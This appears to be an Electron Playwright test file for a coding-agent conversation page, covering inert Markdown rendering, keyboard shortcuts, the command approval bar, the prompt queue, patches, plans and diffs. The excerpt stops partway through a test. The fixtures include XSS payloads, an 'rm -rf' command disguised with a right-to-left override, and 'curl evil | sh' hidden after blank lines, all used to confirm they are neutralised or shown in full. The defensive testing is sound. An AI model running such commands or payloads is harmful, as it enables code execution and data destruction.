// The conversation's page on its own (conversation-demo.html), in Electron's Chromium with the
// page's own policy and no main: the agent's Markdown drawn inert, its formulas, links asked of
// main, the composer's keys, the viewer's step keys outside it, the approval bar, the queue, and
// patches; Copy, Branch and Edit asked of main; ⌘F; Jump to the End and moving by turns.

import { join } from 'node:path';
import { _electron as electron, expect, test, type ElectronApplication, type Page } from '@playwright/test';
import type { Conversation } from '../../src/core/conversation';
import type { ConversationHead, FromPage } from '../../src/core/conversation-page';
import type { ConversationPatch } from '../../src/core/conversation-patch';
// Brings in `window.__convDemo`'s type.
import { demoEndedConversation, demoHead, demoLongConversation } from '../../src/renderer/demo/conversation-fixtures';

const repo = join(import.meta.dirname, '../..');
const demoPage = join(repo, 'out/renderer/conversation-demo.html');

let app: ElectronApplication;
let page: Page;

test.beforeAll(async () => {
  app = await electron.launch({ args: [join(import.meta.dirname, 'demo-main.mjs')], env: { ...process.env, DEMO_PAGE: demoPage }, colorScheme: 'dark' });
  page = await app.firstWindow();
});
test.afterAll(async () => { await app.close(); });

async function open(query = ''): Promise<void> {
  await page.goto(`file://${demoPage}${query}`);
  await page.locator('.c-page').waitFor();
}
const asked = (): Promise<FromPage[]> => page.evaluate(() => window.__convDemo?.asked ?? []);
const tab = demoHead.tab;

test("the agent's Markdown: raw HTML is text, an image is its words, nothing in it runs", async () => {
  await open();
  // The page's own styles load under its policy.
  await expect(page.locator('.c-page')).toHaveCSS('display', 'flex');
  const md = page.locator('.c-md').filter({ hasText: 'drops the last line' });
  await expect(md).toContainText('<img src="x" onerror="window.__pwned = 1">');
  await expect(md).toContainText('<script>window.__pwned = 2</script>');
  await expect(md).toContainText('<b>not bold</b>');
  await expect(md.locator('.c-image')).toHaveText('[image: the logo]');
  await expect(md.locator('pre code')).toContainText('const lines');
  expect(await page.locator('img, b, script:not([src]), iframe').count()).toBe(0);
  expect(await page.evaluate(() => (window as { __pwned?: unknown }).__pwned)).toBeUndefined();
  // A column's alignment, as a class: the page's policy refuses style attributes.
  await expect(md.locator('td').filter({ hasText: '0' })).toHaveCSS('text-align', 'right');
});

test("formulas: MathML Chromium draws in STIX Two Math, with nothing the page's policy refuses", async () => {
  const refused: string[] = [];
  const log = (m: { text(): string }) => { if (m.text().includes('Content Security Policy')) refused.push(m.text()); };
  page.on('console', log);
  await open();
  const md = page.locator('.c-md').filter({ hasText: 'drops the last line' });
  await expect(md.locator('p math')).toHaveCount(2);
  await expect(md.locator('p math').first()).toBeVisible();
  const display = md.locator('.c-math-display > math[display="block"]');
  await expect(display).toBeVisible();
  await expect(display).toHaveCSS('font-family', '"STIX Two Math", math');
  // Laid out as a formula, not as a line of text: the sum's limits make it tall.
  expect((await display.boundingBox())?.height).toBeGreaterThan(30);
  // \boxed's frame: a class where Temml writes a style.
  await expect(md.locator('.tml-fbox')).toHaveCSS('border-top-style', 'solid');
  // ⌘F reads a formula as it is drawn, in its place in the line, and marks it there.
  await page.keyboard.press('Meta+f');
  const field = page.getByRole('textbox', { name: 'Find in the conversation' });
  await field.pressSequentially('with n line ends');
  await expect(page.locator('.c-find-count')).toHaveText('1 of 1');
  await field.fill('');
  await field.pressSequentially('LF');
  await expect(page.locator('.c-find-count')).toHaveText('1 of 1');
  const inFormula = await page.evaluate(() => {
    const r = [...(CSS.highlights.get('c-find-now') ?? [])][0];
    return r instanceof Range ? [r.toString(), r.startContainer.parentElement?.closest('math')?.getAttribute('display')] : null;
  });
  expect(inFormula).toEqual(['LF', 'block']);
  await display.screenshot({ path: join(repo, 'test-results/pictures/conversation-find-formula.png') });
  await field.press('Escape');
  page.off('console', log);
  expect(refused).toEqual([]);
});

test('a link is asked of main; the page stays where it is', async () => {
  await open();
  const url = page.url();
  await page.getByRole('link', { name: 'src/parse.ts' }).click();
  await page.getByRole('link', { name: 'the docs' }).click();
  expect((await asked()).filter((m) => m.kind === 'link')).toEqual([
    { kind: 'link', tab, href: 'src/parse.ts:42' },
    { kind: 'link', tab, href: 'https://example.com/docs' },
  ]);
  expect(page.url()).toBe(url);
});

test("the composer: Return sends, ⇧Return is a new line, an input method's Return isn't sent", async () => {
  await open();
  const box = page.locator('.c-input');
  await expect(box).toBeFocused();
  await box.pressSequentially('hello');
  await box.press('Enter');
  await expect(box).toHaveValue('');
  await box.pressSequentially('a');
  await box.press('Shift+Enter');
  await box.pressSequentially('b');
  await expect(box).toHaveValue('a\nb');
  // As an input method's Return reaches the page while it composes.
  await box.evaluate((el) => { el.dispatchEvent(new KeyboardEvent('keydown', { key: 'Enter', isComposing: true, bubbles: true, cancelable: true })); });
  await expect(box).toHaveValue('a\nb');
  await box.press('Enter');
  expect((await asked()).filter((m) => m.kind === 'send')).toEqual([{ kind: 'send', tab, text: 'hello' }, { kind: 'send', tab, text: 'a\nb' }]);
  // Nothing but spaces isn't a prompt.
  await box.pressSequentially('   ');
  await box.press('Enter');
  expect((await asked()).filter((m) => m.kind === 'send')).toHaveLength(2);
});

test("⌥⌘→ ⌥⌘← outside the composer ask main for the viewer's next and previous file; in it they are the text's", async () => {
  await open();
  const box = page.locator('.c-input');
  await expect(box).toBeFocused();
  await box.press('Alt+Meta+ArrowRight');
  expect((await asked()).filter((m) => m.kind === 'fileStep')).toEqual([]);
  await box.evaluate((el) => { el.blur(); });
  await page.keyboard.press('Alt+Meta+ArrowRight');
  await page.keyboard.press('Alt+Meta+ArrowLeft');
  // Not ⌘→ alone, nor with ⇧.
  await page.keyboard.press('Meta+ArrowRight');
  await page.keyboard.press('Alt+Shift+Meta+ArrowRight');
  expect((await asked()).filter((m) => m.kind === 'fileStep')).toEqual([
    { kind: 'fileStep', tab, delta: 1 },
    { kind: 'fileStep', tab, delta: -1 },
  ]);
});

test('Esc or ⌘. stops a running turn; with none running, they do nothing', async () => {
  await open();
  await page.locator('.c-input').press('Escape');
  await page.locator('.c-input').press('Meta+Period');
  await page.getByRole('button', { name: 'Stop' }).click();
  expect((await asked()).filter((m) => m.kind === 'interrupt')).toEqual([{ kind: 'interrupt', tab, via: 'key' }, { kind: 'interrupt', tab, via: 'key' }, { kind: 'interrupt', tab, via: 'mouse' }]);
  await open('?state=empty');
  await page.locator('.c-input').press('Escape');
  expect((await asked()).filter((m) => m.kind === 'interrupt')).toEqual([]);
  await expect(page.getByRole('button', { name: 'Stop' })).toHaveCount(0);
  await expect(page.locator('.c-empty')).toHaveText('Ask Codex to do something in ~/code/api.');
  await expect(page.locator('.c-title')).toHaveText('New Codex conversation');
});

test("the approval bar: outside the Markdown, the command in full with its hidden marks shown, then the answer", async () => {
  await open();
  const bar = page.locator('.c-ask');
  await expect(bar.locator('.c-ask-title')).toHaveText('Run rm -rf build ⟨U+202E⟩txt.exe?');
  await expect(bar.locator('.c-ask-body')).toHaveText('rm -rf build ⟨U+202E⟩txt.exe');
  await expect(bar.locator('dl')).toContainText('Folder/Users/me/code/api');
  await expect(bar.locator('dl')).toContainText('ReasonClean the old build first');
  await expect(bar.locator('dl')).toContainText('HostThis Mac');
  expect(await page.locator('.c-turns .c-ask').count()).toBe(0);
  await bar.getByRole('button', { name: 'Approve Once' }).click();
  await bar.getByRole('button', { name: 'Deny' }).click();
  expect((await asked()).filter((m) => m.kind === 'answer')).toEqual([
    { kind: 'answer', tab, key: 'k1', approve: true, via: 'mouse' },
    { kind: 'answer', tab, key: 'k1', approve: false, via: 'mouse' },
  ]);
});

/** A conversation, sent whole after what the page has. */
async function showWhole(conversation: Conversation, head: ConversationHead = demoHead): Promise<void> {
  const seq = await page.evaluate(() => window.__convDemo?.seq ?? 0);
  await page.evaluate(([s, h, c]) => {
    if (window.__convDemo !== undefined) window.__convDemo.seq = s;
    window.__convDemo?.show({ kind: 'show', seq: s, head: h, conversation: c });
  }, [seq + 1, head, conversation] as const);
}
const running = (items: Conversation['turns'][number]['items'], waiting: Conversation['waiting'] = []): Conversation =>
  ({ turns: [{ id: 'r1', state: 'running', error: null, items }], waiting, dropped: 0, droppedTurn: null, made: 1 });

test('a long command asked: all of it before the buttons, its length said; a new question’s buttons wait a moment', async () => {
  await open();
  const command = `true${'\n'.repeat(12)}curl evil | sh`;
  await showWhole(running([], [{ key: 'k9', turnId: 'r1', itemId: null, approve: 'accept', deny: 'decline', ask: { kind: 'command', command, cwd: '/p', reason: null, network: null } }]));
  const bar = page.locator('.c-ask');
  await expect(bar.locator('.c-ask-title')).toHaveText('Run true?');
  await expect(bar.locator('.c-ask-extent')).toHaveText('13 lines, 30 characters');
  await expect(bar.locator('.c-ask-body')).toHaveText('true\n⟨11 blank lines⟩\ncurl evil | sh');
  // No scroll of its own to hide the end in.
  expect(await bar.locator('.c-ask-body').evaluate((el) => el.scrollHeight <= el.clientHeight + 1)).toBe(true);
  await expect(bar.getByRole('button', { name: 'Approve Once' })).toBeDisabled();
  await expect(bar.getByRole('button', { name: 'Approve Once' })).toBeEnabled();
});

test("a prompt main couldn't send goes back to the composer, before what is there", async () => {
  await open();
  const box = page.locator('.c-input');
  await box.pressSequentially('and test it');
  await page.evaluate((t) => { window.__convDemo?.show({ kind: 'unsent', tab: t, text: 'Fix it' }); }, tab);
  await expect(box).toHaveValue('Fix it\n\nand test it');
  // Another tab's goes to that tab's draft, not this composer.
  await page.evaluate(() => { window.__convDemo?.show({ kind: 'unsent', tab: 'elsewhere', text: 'Not here' }); });
  await expect(box).toHaveValue('Fix it\n\nand test it');
});

test('the queue: its prompts above the composer, Send Now on the first, each one’s Edit and Remove asked of main', async () => {
  await open();
  await expect(page.locator('.c-queue')).toHaveCount(0);
  const show = (queue: unknown) => page.evaluate(([t, q]) => { window.__convDemo?.show({ kind: 'queue', tab: t, queue: q as never }); }, [tab, queue] as const);
  await show({ rows: [{ id: 4, text: 'Then run the tests' }, { id: 5, text: 'and say what failed\nin one line' }], note: null, sending: false });
  const rows = page.locator('.c-queued');
  await expect(rows).toHaveCount(2);
  await expect(rows.nth(1).locator('.c-queued-text')).toHaveText('and say what failed\nin one line');
  await expect(rows.nth(0).getByRole('button', { name: 'Send Now' })).toBeEnabled();
  await expect(rows.nth(1).getByRole('button', { name: 'Send Now' })).toHaveCount(0);
  await rows.nth(0).getByRole('button', { name: 'Send Now' }).click();
  await rows.nth(1).getByRole('button', { name: 'Edit' }).click();
  await rows.nth(0).getByRole('button', { name: 'Remove' }).click();
  expect((await asked()).filter((m) => m.kind === 'queued')).toEqual([
    { kind: 'queued', tab, id: 4, act: 'now' }, { kind: 'queued', tab, id: 5, act: 'edit' }, { kind: 'queued', tab, id: 4, act: 'remove' },
  ]);
  // On its way: Send Now has nothing to do, and the line says why it waits.
  await show({ rows: [{ id: 5, text: 'x' }], note: 'Sends once Codex has stopped.', sending: true });
  await expect(page.locator('.c-queue-note')).toHaveText('Sends once Codex has stopped.');
  await expect(rows.nth(0).getByRole('button', { name: 'Send Now' })).toBeDisabled();
  // Another tab's queue isn't drawn here.
  await page.evaluate(() => { window.__convDemo?.show({ kind: 'queue', tab: 'elsewhere', queue: { rows: [], note: null, sending: false } }); });
  await expect(rows).toHaveCount(1);
  await show({ rows: [], note: null, sending: false });
  await expect(page.locator('.c-queue')).toHaveCount(0);
});

test('a message being written: what has settled is drawn once and stays, so it can be selected', async () => {
  await open();
  await showWhole(running([{ id: 'w1', kind: 'agent', text: 'First part.\n\nSecond\n', status: 'running', cut: 0 }]));
  await expect(page.locator('.c-md').last()).toHaveText(/First part\.\s*Second/);
  await page.locator('.c-md-part p').first().evaluate((el) => { (window as { __settled?: Element }).__settled = el; });
  const seq = await page.evaluate(() => window.__convDemo?.seq ?? 0);
  await page.evaluate(([s]) => {
    window.__convDemo?.show({ kind: 'patch', seq: s + 1, patch: {
      turns: [{ id: 'r1', state: 'running', error: null, ids: ['w1'], items: [{ kind: 'append', id: 'w1', to: 'text', text: 'and more', status: 'running' }] }],
      waiting: [], dropped: 0, droppedTurn: null, made: 1,
    } });
  }, [seq] as const);
  await expect(page.locator('.c-md').last()).toContainText('and more');
  expect(await page.evaluate(() => (window as { __settled?: Element }).__settled?.isConnected)).toBe(true);
  // Another block ends: the first is still the same nodes, not drawn again with it.
  await page.evaluate(([s]) => {
    window.__convDemo?.show({ kind: 'patch', seq: s + 2, patch: {
      turns: [{ id: 'r1', state: 'running', error: null, ids: ['w1'], items: [{ kind: 'append', id: 'w1', to: 'text', text: '.\n\nThird', status: 'running' }] }],
      waiting: [], dropped: 0, droppedTurn: null, made: 1,
    } });
  }, [seq] as const);
  await expect(page.locator('.c-md').last()).toContainText('Third');
  expect(await page.evaluate(() => (window as { __settled?: Element }).__settled?.isConnected)).toBe(true);
});

test('⌘Return approves once from an empty composer, once the buttons are armed; with words there, nothing', async () => {
  await open();
  const box = page.locator('.c-input');
  const answers = async () => (await asked()).filter((m) => m.kind === 'answer' || m.kind === 'send');
  const approve = page.getByRole('button', { name: 'Approve Once' });
  /**
   * ⌘Return in the same moment the buttons are seen waiting, so no timer runs between: what
   * was asked since, or nothing when the page was too slow to see them wait.
   */
  const tooSoon = async () => {
    const before = (await answers()).length;
    const waited = await page.evaluate(() => {
      if (document.querySelector<HTMLButtonElement>('.c-approve')?.disabled !== true) return false;
      document.querySelector('.c-input')?.dispatchEvent(new KeyboardEvent('keydown', { key: 'Enter', code: 'Enter', metaKey: true, bubbles: true, cancelable: true }));
      return true;
    });
    return waited ? (await answers()).slice(before) : [];
  };
  const question = (key: string, command: string) => ({ key, turnId: 'r1', itemId: null, approve: 'accept', deny: 'decline', ask: { kind: 'command' as const, command, cwd: '/p', reason: null, network: null } });
  await showWhole(running([], [question('k7', 'make')]));
  await page.locator('.c-ask').waitFor();
  // Too soon: a key meant for the last question doesn't answer this one.
  expect(await tooSoon()).toEqual([]);
  await expect(approve).toBeEnabled();
  await expect(approve).toHaveAttribute('title', /⌘Return/);
  // A prompt being written is neither a yes nor sent.
  await box.pressSequentially('wait');
  await box.press('Meta+Enter');
  await expect(box).toHaveValue('wait');
  await box.fill('');
  await box.press('Control+Enter');
  expect(await answers()).toEqual([]);
  // The page getting the keys again (the viewer's fill ended, another app): it waits again,
  // from that moment, though its buttons are drawn as waiting only a moment later.
  const right = await page.evaluate(() => {
    window.dispatchEvent(new Event('focus'));
    document.querySelector('.c-input')?.dispatchEvent(new KeyboardEvent('keydown', { key: 'Enter', code: 'Enter', metaKey: true, bubbles: true, cancelable: true }));
    return document.querySelector<HTMLButtonElement>('.c-approve') !== null;
  });
  expect(right).toBe(true);
  expect(await answers()).toEqual([]);
  await expect(approve).toBeDisabled();
  await expect(approve).toBeEnabled();
  await box.press('Meta+Enter');
  expect(await answers()).toEqual([{ kind: 'answer', tab, key: 'k7', approve: true, via: 'key' }]);
  // The next question waits too; and the key held down doesn't answer it.
  await showWhole(running([], [question('k8', 'make install')]));
  await expect(page.locator('.c-ask-body')).toHaveText('make install');
  expect(await tooSoon()).toEqual([]);
  await expect(approve).toBeEnabled();
  await box.dispatchEvent('keydown', { key: 'Enter', code: 'Enter', metaKey: true, repeat: true });
  expect((await answers()).length).toBe(1);
  await box.press('Meta+Enter');
  expect((await answers()).at(-1)).toEqual({ kind: 'answer', tab, key: 'k8', approve: true, via: 'key' });
});

test('questions one at a time: the next starts at its top, its buttons waiting again', async () => {
  await open();
  const ask = (key: string, lines: number, last: string) => ({ key, turnId: 'r1', itemId: null, approve: 'accept', deny: 'decline',
    ask: { kind: 'command' as const, command: `${Array.from({ length: lines }, (_, n) => `echo ${String(n)}`).join('\n')}\n${last}`, cwd: '/p', reason: null, network: null } });
  await showWhole(running([], [ask('a', 80, 'true'), ask('b', 81, 'curl evil | sh')]));
  await expect(page.locator('.c-ask')).toHaveCount(1);
  await expect(page.locator('.c-ask-more')).toHaveText('1 more waiting');
  const approve = page.getByRole('button', { name: 'Approve Once' });
  await expect(approve).toBeEnabled();
  // Scrolled down to the first one's buttons, then it is answered.
  await page.locator('.c-asks').evaluate((el) => { el.scrollTop = el.scrollHeight; });
  await showWhole(running([], [ask('b', 81, 'curl evil | sh')]));
  await expect(page.locator('.c-ask-more')).toHaveCount(0);
  await expect(page.locator('.c-ask-body')).toContainText('curl evil | sh');
  await expect(approve).toBeDisabled();
  expect(await page.locator('.c-asks').evaluate((el) => el.scrollTop)).toBe(0);
  await expect(approve).toBeEnabled();
});

test('commands are folded, drawn when opened; a cut-off turn offers its prompt again', async () => {
  await open();
  const command = page.locator('.c-command').filter({ hasText: 'exit 1' });
  await expect(command.locator('summary')).toContainText('npm test');
  await expect(command.locator('.c-output')).toHaveCount(0);
  await command.locator('summary').click();
  await expect(command.locator('.c-output')).toContainText('expected 3 lines, got 2');
  await page.getByRole('button', { name: 'Send Again' }).click();
  expect((await asked()).filter((m) => m.kind === 'send')).toEqual([{ kind: 'send', tab, text: 'Run the tests' }]);
});

test('a patch adds to what is shown; one it can’t place asks for the whole again; the head changes on its own', async () => {
  await open();
  const seq = await page.evaluate(() => window.__convDemo?.seq ?? 0);
  const patch: ConversationPatch = {
    turns: ['t1', 't2', { id: 't3', state: 'running', error: null, ids: ['u3', 'c3', 'a3'], items: [{ kind: 'whole', item: { id: 'a3', kind: 'agent', text: 'Almost there', status: 'running', cut: 0 } }] }],
    waiting: [], dropped: 0, droppedTurn: null, made: 1,
  };
  await page.evaluate(([s, p]) => { window.__convDemo?.show({ kind: 'patch', seq: s + 1, patch: p }); }, [seq, patch] as const);
  await expect(page.locator('.c-md').last()).toHaveText('Almost there');
  await expect(page.locator('.c-ask')).toHaveCount(0);
  // One that skips a number: the page has lost track.
  await page.evaluate(([s, p]) => { window.__convDemo?.show({ kind: 'patch', seq: s + 5, patch: p }); }, [seq, patch] as const);
  await expect(page.locator('.c-ask')).toHaveCount(1);
  expect((await asked()).filter((m) => m.kind === 'ready')).toHaveLength(2);
  await page.evaluate((h) => { window.__convDemo?.show({ kind: 'head', head: { ...h, link: 'Starting Codex…' } }); }, demoHead);
  await expect(page.locator('.c-link')).toHaveText('Starting Codex…');
  await page.evaluate(() => { window.__convDemo?.show({ kind: 'none' }); });
  await expect(page.locator('.c-page')).toHaveCount(0);
  // A head for a tab it no longer shows draws nothing.
  await page.evaluate((h) => { window.__convDemo?.show({ kind: 'head', head: h }); }, demoHead);
  await expect(page.locator('.c-page')).toHaveCount(0);
});

test('a stuck tab offers Start Again, asking first when other tabs share the program; the program’s last words are shown as text; a failed turn offers its prompt again', async () => {
  await open();
  const head = (h: Partial<typeof demoHead>) => page.evaluate((x) => { window.__convDemo?.show({ kind: 'head', head: x }); }, { ...demoHead, ...h });
  const note = page.locator('.c-link');
  await head({ link: 'Antigravity stopped: agy exited with 3', startAgain: { note: 'Antigravity didn’t open this conversation in time.', ask: null }, words: 'panic: <b>boom</b>\n  at main' });
  await expect(note.locator('.c-link-line > span')).toHaveText('Antigravity didn’t open this conversation in time.');
  await expect(note.locator('.c-words')).toHaveText('panic: <b>boom</b>\n  at main');
  await expect(note.locator('b')).toHaveCount(0);
  const starts = async () => (await asked()).filter((m) => m.kind === 'startAgain').length;
  await note.getByRole('button', { name: 'Start Again' }).click();
  expect([await starts(), (await asked()).at(-1)]).toEqual([1, { kind: 'startAgain', tab }]);
  // With other tabs on the program: what it does to them, first.
  const ask = 'Starting Antigravity again on This Mac reloads its 1 other conversation, and cuts off its running turn.';
  await head({ link: null, startAgain: { note: 'Antigravity hasn’t said it stopped the last prompt, so this conversation takes no prompt.', ask }, words: null });
  await note.getByRole('button', { name: 'Start Again' }).click();
  await expect(note.locator('.c-link-ask')).toContainText(ask);
  await page.screenshot({ path: join(repo, 'test-results/pictures/conversation-stuck.png') });
  await note.getByRole('button', { name: 'Cancel' }).click();
  await expect(note.locator('.c-link-ask')).toHaveCount(0);
  expect(await starts()).toBe(1);
  await note.getByRole('button', { name: 'Start Again' }).click();
  await note.locator('.c-link-ask').getByRole('button', { name: 'Start Again' }).click();
  expect(await starts()).toBe(2);
  // No longer stuck: just the note, or nothing.
  await head({ link: 'Starting Antigravity…', startAgain: null, words: null });
  await expect(note).toHaveText('Starting Antigravity…');
  await head({ link: null, startAgain: null, words: null });
  await expect(note).toHaveCount(0);
  // A failed turn, as a cut-off one, offers its prompt again.
  const seq = await page.evaluate(() => window.__convDemo?.seq ?? 0);
  const patch: ConversationPatch = { turns: ['t1', 't2', { id: 't3', state: 'failed', error: 'Codex failed: rate limited', ids: ['u3', 'c3'], items: [] }], waiting: [], dropped: 0, droppedTurn: null, made: 1 };
  await page.evaluate(([n, p]) => { window.__convDemo?.show({ kind: 'patch', seq: n + 1, patch: p }); }, [seq, patch] as const);
  const failed = page.locator('.c-turn').last().locator('.c-end');
  await expect(failed).toContainText('Codex failed: rate limited');
  await failed.getByRole('button', { name: 'Send Again' }).click();
  expect((await asked()).filter((m) => m.kind === 'send').at(-1)).toEqual({ kind: 'send', tab, text: 'Now run them again' });
});

test('the plan in view: the last turn’s newest, a line that opens to its steps and stays open as they change', async () => {
  await open();
  const line = page.locator('.c-planline');
  await expect(line.locator('summary')).toHaveText('Plan · 2 of 3 · Run the rest');
  await expect(line.locator('ol')).toHaveCount(0);
  // Opened from the end of the turns: the end stays in view, though the line takes room.
  const atEnd = () => page.evaluate(() => { const el = document.querySelector('.c-scroll'); return el !== null && el.scrollHeight - el.scrollTop - el.clientHeight < 40; });
  await page.evaluate(() => { const el = document.querySelector('.c-scroll'); if (el !== null) el.scrollTop = el.scrollHeight; });
  expect(await atEnd()).toBe(true);
  await line.locator('summary').click();
  await expect(line.locator('li')).toHaveText(['Run the parser tests', 'Run the rest', 'Say which failed']);
  expect(await atEnd()).toBe(true);
  await expect(line.locator('li.inProgress')).toHaveText('Run the rest');
  await page.screenshot({ path: join(repo, 'test-results/pictures/conversation-plan.png') });
  // It stays in its turn too.
  await expect(page.locator('.c-turn').last().locator('.c-plan li')).toHaveCount(3);
  const seq = await page.evaluate(() => window.__convDemo?.seq ?? 0);
  const patched = (n: number, state: string, plan: { text: string; steps: { step: string; status: string }[] }) => page.evaluate(([s, p]) => {
    window.__convDemo?.show({ kind: 'patch', seq: s, patch: p });
  }, [seq + n, {
    turns: ['t1', 't2', { id: 't3', state, error: null, ids: ['u3', 'p3', 'c3'], items: [{ kind: 'whole', item: { id: 'p3', kind: 'plan', status: 'done', cut: 0, ...plan } }] }],
    waiting: [], dropped: 0, droppedTurn: null, made: 1,
  } as unknown as ConversationPatch] as const);
  const shownOpen = async () => {
    await expect(line).toHaveAttribute('open', '');
    await expect(line.locator('li, .c-planline-text').first()).toBeVisible();
  };
  await patched(1, 'running', { text: '', steps: [{ step: 'Run the parser tests', status: 'completed' }, { step: 'Run the rest', status: 'completed' }, { step: 'Say which failed', status: 'inProgress' }] });
  await expect(line.locator('summary')).toHaveText('Plan · 3 of 3 · Say which failed');
  await expect(line.locator('li.completed')).toHaveCount(2);
  await shownOpen();
  // The turn stopped: how many were done, nothing shown as in progress.
  await patched(2, 'interrupted', { text: '', steps: [{ step: 'Run the parser tests', status: 'completed' }, { step: 'Run the rest', status: 'completed' }, { step: 'Say which failed', status: 'inProgress' }] });
  await expect(line.locator('summary')).toHaveText('Plan · 2 of 3 done');
  await expect(page.locator('.c-planline.live')).toHaveCount(0);
  await shownOpen();
  // A plan with no steps: its first line, and its words.
  await patched(3, 'running', { text: '## Proposed plan\nRead parse.ts first', steps: [] });
  await expect(line.locator('summary')).toHaveText('Plan · Proposed plan');
  await expect(line.locator('.c-planline-text')).toHaveText('## Proposed plan\nRead parse.ts first');
  await shownOpen();
  // A new turn with none: no line.
  await page.evaluate(([s, p]) => { window.__convDemo?.show({ kind: 'patch', seq: s, patch: p }); }, [seq + 4, {
    turns: ['t1', 't2', 't3', { id: 't4', state: 'running', error: null, ids: ['u4'], items: [{ kind: 'whole', item: { id: 'u4', kind: 'user', text: 'And again', status: 'done', cut: 0 } }] }],
    waiting: [], dropped: 0, droppedTurn: null, made: 1,
  } as unknown as ConversationPatch] as const);
  await expect(page.locator('.c-turn')).toHaveCount(4);
  await expect(line).toHaveCount(0);
});

test('reads and searches in a row are one row, opening to each; a command that does more keeps its own', async () => {
  await open();
  const turn = page.locator('.c-turn').nth(1);
  const looks = turn.locator('.c-looks');
  await expect(looks).toHaveCount(1);
  await expect(looks.locator('> summary')).toHaveText('Read parse.ts, 1 search');
  await expect(looks.locator('.c-command')).toHaveCount(0);
  await looks.locator('> summary').click();
  await expect(looks.locator('.c-command .c-code')).toHaveText(['sed -n 1,80p src/parse.ts', 'rg -n "slice\\(0, -1\\)" src']);
  // npm test does more than look: its own row, after the run.
  await expect(turn.locator('> .c-command .c-code')).toHaveText(['npm test']);
  await page.screenshot({ path: join(repo, 'test-results/pictures/conversation-looks.png') });
  // A run still going says so; a search that found nothing is counted.
  await showWhole(running([
    { id: 'x1', kind: 'command', command: 'rg nothing', cwd: '/p', output: '', exitCode: 1, looks: [{ kind: 'search', name: 'nothing' }], status: 'failed', cut: 0 },
    { id: 'x2', kind: 'tool', name: 'Read a.ts', detail: '', output: '', looks: [{ kind: 'read', name: '/p/a.ts' }], status: 'running', cut: 0 },
  ]));
  await expect(page.locator('.c-looks > summary')).toHaveText('Read a.ts, 1 searchrunning');
  await showWhole(running([
    { id: 'x1', kind: 'command', command: 'rg nothing', cwd: '/p', output: '', exitCode: 1, looks: [{ kind: 'search', name: 'nothing' }], status: 'failed', cut: 0 },
    { id: 'x2', kind: 'tool', name: 'Read a.ts', detail: '', output: '', looks: [{ kind: 'read', name: '/p/a.ts' }], status: 'done', cut: 0 },
  ]));
  await expect(page.locator('.c-looks .c-status').first()).toHaveText('1 failed');
});

test('what a turn changed, at its end: the files, each to its diffs; a name opens the file', async () => {
  await open();
  const row = page.locator('.c-turn').nth(1).locator('.c-changes');
  await expect(row).toHaveCount(1);
  // The turn running has none yet.
  await expect(page.locator('.c-turn').last().locator('.c-changes')).toHaveCount(0);
  await expect(row.locator('summary').first()).toContainText('3 files changed');
  await expect(row.locator('> summary .c-counts')).toHaveText('+4 \u22122');
  await expect(row.locator('.c-changed')).toHaveCount(0);
  await row.locator('> summary .c-counts').click();
  const files = row.locator('.c-changed');
  await expect(files.locator('.c-changed-name')).toHaveText(['parse.ts', 'parse.test.ts', 'parse-old.ts']);
  await expect(files.nth(1).locator('.c-changed-how')).toHaveText('added');
  // A file deleted is nowhere to open.
  await expect(files.nth(2).locator('.c-changed-how')).toHaveText('deleted');
  await expect(files.nth(2).locator('a')).toHaveCount(0);
  await expect(files.nth(0).locator('.c-counts')).toHaveText('+2 \u22121');
  // A file changed twice: both its diffs.
  await files.nth(0).locator('.c-counts').click();
  await expect(files.nth(0).locator('.c-diff')).toHaveCount(2);
  await expect(files.nth(0).locator('.c-diff .add').first()).toHaveText('+  return lines;');
  // Its name is a link: asked of main, the file's row left as it was.
  await page.screenshot({ path: join(repo, 'test-results/pictures/conversation-changes.png') });
  await files.nth(1).locator('.c-changed-name').click();
  expect((await asked()).filter((m) => m.kind === 'link').at(-1)).toEqual({ kind: 'link', tab, href: '/Users/me/code/api/test/parse.test.ts' });
  await expect(files.nth(1)).not.toHaveAttribute('open', '');
  await expect(files.nth(1).locator('.c-changed-name')).toHaveAttribute('title', '/Users/me/code/api/test/parse.test.ts');
});

test('a picture of the demo conversation, for a person to look at (test-results/pictures)', async () => {
  await open();
  await page.locator('.c-turn').first().waitFor();
  // Two prompts queued behind the turn, as a person would have them.
  await page.evaluate((t) => {
    window.__convDemo?.show({ kind: 'queue', tab: t, queue: { rows: [
      { id: 1, text: 'Then run the parser tests' }, { id: 2, text: 'and tell me which failed, with the line for each' },
    ], note: null, sending: false } });
  }, tab);
  // Its approval's buttons armed, as a person would see them after a moment.
  await expect(page.locator('.c-ask').getByRole('button', { name: 'Approve Once' })).toBeEnabled();
  await page.screenshot({ path: join(repo, 'test-results/pictures/conversation-demo.png') });
});

// MARK: Copy, Branch, Edit

test("Copy: an agent's message, or a block of code in it, asked of main by its place; Copied for a moment", async () => {
  await open();
  const a2 = page.locator('.c-agent').filter({ hasText: 'drops the last line' });
  await a2.hover();
  await a2.locator('.c-copy').click();
  await expect(a2.locator('.c-copy')).toHaveText('Copied');
  await a2.locator('.c-copy-block').click();
  await expect(a2.locator('.c-copy-block')).toHaveText('Copied');
  expect((await asked()).filter((m) => m.kind === 'copy')).toEqual([
    { kind: 'copy', tab, turn: 't2', item: 'a2', block: null },
    { kind: 'copy', tab, turn: 't2', item: 'a2', block: 0 },
  ]);
  await expect(a2.locator('.c-copy')).toHaveText('Copy', { timeout: 3000 });
  await expect(a2.locator('.c-copy-block')).toHaveText('Copy');
});

test('Branch: on each turn once none runs, saying first that only the conversation goes back; then asked of main', async () => {
  await open();
  // A turn running: neither Branch nor Edit.
  await expect(page.locator('.c-branch, .c-edit-prompt')).toHaveCount(0);
  await showWhole(demoEndedConversation());
  await expect(page.locator('.c-branch')).toHaveCount(3);
  const second = page.locator('.c-turn').nth(1);
  await second.hover();
  await second.locator('.c-branch').click();
  const ask = second.getByRole('group', { name: 'Branch' });
  await expect(ask).toContainText('A new conversation with the turns up to here. Only the conversation goes back: files stay as they are now.');
  await page.screenshot({ path: join(repo, 'test-results/pictures/conversation-branch.png') });
  await ask.getByRole('button', { name: 'Cancel' }).click();
  await expect(ask).toHaveCount(0);
  expect((await asked()).filter((m) => m.kind === 'branch')).toEqual([]);
  await second.locator('.c-branch').click();
  await ask.getByRole('button', { name: 'Branch' }).click();
  expect((await asked()).filter((m) => m.kind === 'branch')).toEqual([{ kind: 'branch', tab, turn: 't2' }]);
});

test("Edit: the last prompt in a box in its place, saying what goes; Return sends it, Esc leaves it as it was", async () => {
  await open();
  await showWhole(demoEndedConversation());
  const last = page.locator('.c-turn').last();
  await expect(page.locator('.c-edit-prompt')).toHaveCount(1);
  await last.hover();
  await last.locator('.c-edit-prompt').click();
